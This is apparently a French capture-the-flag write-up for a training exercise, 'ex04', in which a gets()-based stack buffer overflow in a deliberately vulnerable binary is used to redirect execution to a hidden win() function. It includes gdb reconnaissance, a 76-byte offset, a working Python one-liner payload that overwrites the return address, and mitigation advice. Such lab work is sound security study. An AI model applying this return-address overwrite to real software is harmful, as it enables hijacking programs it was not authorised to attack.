# ex04 – Débordement de tampon : détournement du flux de code

## Objectif
Le but de cet exercice est de modifier le flux de code du binaire vulnérable afin qu'il exécute la fonction cachée `win()`, affichant le message `code flow successfully changed` (flux de code modifié avec succès).

---

## Reconnaissance

### Étape 1 – Identifier les symboles et les fonctions
```bash
gdb -q ./bin
(gdb) set disassembly-flavor intel
(gdb) info functions | grep -i win
```
La sortie indique que la fonction `win` est présente à l'adresse suivante :
```
0x080483f4   win
```

### Étape 2 – Désassembler « win »
```bash
(gdb) disassemble win
```
Confirme que « win() » contient un appel « puts » qui affichera notre message de réussite.

---

## Trouver le décalage
Nous avons déterminé que la taille du tampon pour atteindre l'adresse de retour est de **76 octets** par essais et erreurs et tests de modèles.

---

## Développement de l'exploit

### Disposition de la charge utile
1. **Remplissage du tampon** : 76 octets de `A` (`0x41`)
2. **Remplacer l'adresse de retour** : encodage little-endian de `0x080483f4`
3. **Nouvelle ligne** : nécessaire car le binaire utilise `gets()`

### Exécution de la charge utile en une ligne Python
```bash
python3 -c 'import struct,sys; sys.stdout.buffer.write(b"A"*76 + struct.pack("<I",0x080483f4) + b"\n")' | ./bin
```

En cas de succès, vous verrez s'afficher :
```
code flow successfully changed
```

---

## Pourquoi cela fonctionne
Le binaire lit les entrées utilisateur avec `gets()` dans un tampon de taille fixe sans vérification des limites. En envoyant 76 octets pour remplir le tampon et écraser le pointeur de retour enregistré avec l'adresse de `win()`, l'exécution saute à cet endroit au lieu de revenir normalement.

---

## Suggestions d'atténuation
- **Utilisez des fonctions plus sûres** : remplacez `gets()` par `fgets()`.
- **Activez les protections du compilateur** : `-fstack-protector-all`, PIE, RELRO.
- **Vérification des limites** : validez toujours la longueur de l'entrée avant de la copier dans les tampons.

---

**Statut** : ✅ Terminé – `code flow successfully changed` obtenu.